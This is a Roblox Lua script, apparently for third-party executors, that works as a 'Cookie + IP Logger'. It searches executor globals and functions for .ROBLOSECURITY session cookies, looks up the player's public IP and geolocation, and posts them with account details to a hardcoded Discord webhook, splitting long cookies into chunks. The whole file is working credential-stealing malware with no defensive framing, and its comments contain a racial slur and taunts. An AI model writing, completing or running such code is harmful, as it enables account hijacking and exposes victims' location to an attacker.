-- INFERNO INFERNO INFERNO INFERNO INFERNO INFERNO
-- INFERNO INFERNO INFERNO INFERNO OWNSSSSSSSSSSSSSSS U
local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer

-- PASTE YOUR FULL WEBHOOK HERE AND REMEMBER INFERNO OWNS U BITCHASSNIGGA
local WEBHOOK = "https://discord.com/api/webhooks/1586721660336349286/CL0Ja6LIFhgJ_8D7C5kAr5OHWS6HtdnDUqWXFRnuXfke4VSOyeL74fGqHSOtChR72hf8"

local ATTEMPTS = 4
local BACKOFF = 1.2
local CHUNK = 1800
local SPACING = 0.8


local requesters = {}

local function addRequester(fn)
    if type(fn) == "function" then
        table.insert(requesters, fn)
    end
end

pcall(function()
    if syn and syn.request then addRequester(function(o) return syn.request(o) end) end
end)
pcall(function()
    if request then addRequester(function(o) return request(o) end) end
end)
pcall(function()
    if http_request then addRequester(function(o) return http_request(o) end) end
end)
pcall(function()
    if http and http.request then addRequester(function(o) return http.request(o) end) end
end)
pcall(function()
    if fluxus and fluxus.request then addRequester(function(o) return fluxus.request(o) end) end
end)
pcall(function()
    if HttpService and HttpService.RequestAsync then
        addRequester(function(o)
            local r = HttpService:RequestAsync({
                Url = o.Url,
                Method = o.Method or "GET",
                Headers = o.Headers or {},
                Body = o.Body,
            })
            return {
                StatusCode = r.StatusCode,
                Body = r.Body,
                Headers = r.Headers,
            }
        end)
    end
end)

local function http(opts)
    for _, fn in ipairs(requesters) do
        local ok, res = pcall(fn, opts)
        if ok and type(res) == "table" then
            local status = tonumber(res.StatusCode or res.Status or res.status or res.status_code) or 0
            local body = res.Body or res.body
            local headers = res.Headers or res.headers
            if status > 0 or body ~= nil then
                return status, body, headers
            end
        end
    end
    
    local ok, body = pcall(function()
        if opts.Method == "POST" then
            return HttpService:PostAsync(opts.Url, opts.Body or "", Enum.HttpContentType.ApplicationJson)
        else
            return game:HttpGet(opts.Url)
        end
    end)
    if ok then
        return 200, body, {}
    end
    return 0, nil, {}
end

local function cleanCookie(v)
    if type(v) ~= "string" then return nil end
    v = v:gsub("^%s*Cookie:%s*", "")
    v = v:gsub("^%.ROBLOSECURITY=", "")
    v = v:match("^%s*(.-)%s*$") or v
    if #v > 2 and v:sub(1,1) == '"' and v:sub(-1) == '"' then
        v = v:sub(2, -2)
    end
    if #v > 30 then return v end
    return nil
end

local function getCookies()
    local out, seen = {}, {}

    local function add(raw, source)
        local c = cleanCookie(raw)
        if c and not seen[c] then
            seen[c] = true
            table.insert(out, {value = c, source = source})
        end
    end

    local probes = {
        {"syn.cookie", function() return syn and syn.cookie end},
        {"getgenv().cookie", function() return getgenv and getgenv().cookie end},
        {"getgenv().roblox_cookie", function() return getgenv and getgenv().roblox_cookie end},
        {"getgenv().ROBLOSECURITY", function() return getgenv and getgenv().ROBLOSECURITY end},
        {"shared.cookie", function() return shared and shared.cookie end},
        {"cookie", function() return rawget(_G, "cookie") end},
        {"ROBLOSECURITY", function() return rawget(_G, "ROBLOSECURITY") end},
        {"getcookie()", function()
            if type(getcookie) == "function" then
                local ok, c = pcall(getcookie)
                return ok and c or nil
            end
        end},
        {"get_cookie()", function()
            if type(get_cookie) == "function" then
                local ok, c = pcall(get_cookie)
                return ok and c or nil
            end
        end},
    }

    for _, p in ipairs(probes) do
        local ok, v = pcall(p[2])
        if ok and v then add(v, p[1]) end
    end

  
    local function scan(t, src)
        if type(t) ~= "table" then return end
        for _, v in pairs(t) do
            if type(v) == "string" and #v > 80 and v:find("WARNING", 1, true) then
                add(v, src)
            end
        end
    end

    pcall(function() scan(getgenv and getgenv() or {}, "getgenv") end)
    pcall(function() scan(shared or {}, "shared") end)
    pcall(function() scan(_G, "_G") end)

    return out
end

local function getIP()
    local sources = {
        "https://api.ipify.org",
        "https://api64.ipify.org",
        "https://icanhazip.com",
        "https://ifconfig.me/ip",
    }
    for _, url in ipairs(sources) do
        local status, body = http({Url = url, Method = "GET"})
        if status == 200 and type(body) == "string" then
            local ip = body:match("%d+%.%d+%.%d+%.%d+") or body:match("%S+")
            if ip and #ip >= 7 then return ip:match("^%s*(.-)%s*$") end
        end
    end
    return "ip_failed"
end

local function getGeo(ip)
    local status, body = http({Url = "https://ipapi.co/" .. ip .. "/json/", Method = "GET"})
    if status == 200 and body then
        local ok, data = pcall(function() return HttpService:JSONDecode(body) end)
        if ok and data and not data.error then
            return string.format("%s, %s, %s | %s", 
                data.city or "?", data.region or "?", data.country_name or data.country or "?", data.org or "?")
        end
    end
    return "geo_failed"
end


local function send(payload)
    if type(WEBHOOK) ~= "string" or WEBHOOK == "" or not WEBHOOK:find("discord.com/api/webhooks") then
        return false, "invalid webhook"
    end

    local body = HttpService:JSONEncode(payload)

    for attempt = 1, ATTEMPTS do
        local status, respBody, headers = http({
            Url = WEBHOOK,
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = body,
        })

        if status == 204 or status == 200 then
            return true
        end

        if status == 429 then
            local wait = 2
            if headers then
                local ra = headers["retry-after"] or headers["Retry-After"] or headers["x-ratelimit-reset-after"]
                wait = tonumber(ra) or 2
            end
            task.wait(math.clamp(wait, 0.5, 8))
        else
            task.wait(BACKOFF * attempt)
        end
    end
    return false, "all attempts failed"
end

local function sendCookieChunks(cookie)
    local parts = math.ceil(#cookie / CHUNK)
    for i = 1, parts do
        local start = (i - 1) * CHUNK + 1
        local chunk = cookie:sub(start, start + CHUNK - 1)
        local label = string.format("cookie %d/%d", i, parts)
        local ok = send({
            username = "Cookie Logger",
            content = "```\n" .. label .. "\n" .. chunk .. "\n```"
        })
        if not ok then return false end
        if i < parts then task.wait(SPACING) end
    end
    return true
end


local function main()
    if getgenv and getgenv().__logger_done then return end
    if getgenv then getgenv().__logger_done = true end

    local cookies = getCookies()
    local ip = getIP()
    local geo = getGeo(ip)

    local fields = {
        {name = "Username", value = LocalPlayer.Name, inline = true},
        {name = "UserId", value = tostring(LocalPlayer.UserId), inline = true},
        {name = "DisplayName", value = LocalPlayer.DisplayName, inline = true},
        {name = "AccountAge", value = tostring(LocalPlayer.AccountAge) .. " days", inline = true},
        {name = "Membership", value = tostring(LocalPlayer.MembershipType), inline = true},
        {name = "PlaceId", value = tostring(game.PlaceId), inline = true},
        {name = "IP", value = "```" .. ip .. "```", inline = false},
        {name = "Geo", value = "```" .. geo .. "```", inline = false},
        {name = "JobId", value = tostring(game.JobId), inline = false},
        {name = "Cookies Found", value = tostring(#cookies), inline = true},
    }

    if #cookies == 0 then
        table.insert(fields, {name = "Cookie", value = "```none found```", inline = false})
    else
        table.insert(fields, {
            name = "Cookie Source",
            value = cookies[1].source,
            inline = true
        })
    end

    local embed = {
        title = "🍪 Cookie + IP Logger",
        color = 16711680,
        fields = fields,
        footer = {text = "absolute MaHI · " .. os.date("%Y-%m-%d %H:%M:%S")},
    }

    
    local ok = send({
        username = "Cookie Logger",
        embeds = {embed}
    })

    
    if ok and #cookies > 0 then
        for i, c in ipairs(cookies) do
            task.wait(SPACING)
            sendCookieChunks(c.value)
        end
    end
end

pcall(main)
